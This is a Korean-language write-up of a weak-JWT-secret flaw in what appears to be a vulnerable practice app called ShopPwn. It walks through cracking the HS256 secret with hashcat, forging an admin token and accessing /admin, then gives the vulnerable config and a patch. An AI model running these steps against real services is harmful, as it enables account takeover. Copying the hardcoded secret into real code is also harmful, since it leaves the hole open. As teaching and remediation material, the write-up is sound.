# JWT Weak Secret — ShopPwn Write-up

## 개요
- **취약점:** JWT Weak Signing Secret (CWE-321)
- **영향:** JWT 서명 키 크래킹 후 임의 토큰 위조, 권한 상승
- **엔드포인트:** `POST /auth/login` (토큰 발급), 쿠키 `access_token`을 사용하는 모든 엔드포인트

## 재현 방법

### 1단계: 정상 로그인으로 토큰 수집
```bash
curl -X POST http://localhost:8000/auth/login \
  -d "username=testuser&password=testpass" -D - \
  | grep "access_token"
# 응답: access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

### 2단계: hashcat/jwt-cracker로 비밀키 크래킹
```bash
# hashcat으로 HS256 토큰 크래킹
hashcat -a 0 -m 16500 \
  "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwidXNlcm5hbWUiOiJ0ZXN0dXNlciIsInJvbGUiOiJ1c2VyIn0.<서명>" \
  /usr/share/wordlists/rockyou.txt
# 결과: 비밀키 "secret123" 크래킹 성공
```

### 3단계: 크래킹된 키로 관리자 토큰 위조
```bash
python3 - <<'EOF'
from jose import jwt
SECRET = "secret123"
payload = {"sub": "1", "username": "admin", "role": "admin"}
token = jwt.encode(payload, SECRET, algorithm="HS256")
print(token)
EOF
```

### 4단계: 위조 토큰으로 관리자 접근
```bash
curl http://localhost:8000/admin \
  --cookie "access_token=<위조된_관리자_토큰>"
```

## 취약한 코드 (`app/config.py`)
```python
class Settings(BaseSettings):
    database_url: str
    secret_key: str = "secret123"  # 취약: 예측 가능한 기본 비밀키

    class Config:
        env_file = ".env"
```

## 패치 코드
```python
import secrets

class Settings(BaseSettings):
    database_url: str
    # 수정: 환경변수에서만 주입, 기본값 없음 (미설정 시 서버 시작 실패)
    secret_key: str

    class Config:
        env_file = ".env"

# .env 파일에 충분한 엔트로피의 랜덤 키 설정:
# SECRET_KEY=$(python3 -c "import secrets; print(secrets.token_hex(32))")
```

## 원인 / 영향 / 대응
- **원인:** JWT 서명에 `"secret123"` 같은 짧고 예측 가능한 비밀키 사용
- **영향:** 오프라인 사전 공격으로 비밀키 복원, 임의 사용자/관리자 권한 토큰 위조, 전체 인증 체계 붕괴
- **대응:** 충분한 엔트로피(256비트 이상)의 랜덤 키 사용, 비밀키를 환경변수로만 주입(하드코딩 금지), 키 로테이션 정책 수립, RS256(비대칭키) 방식 고려
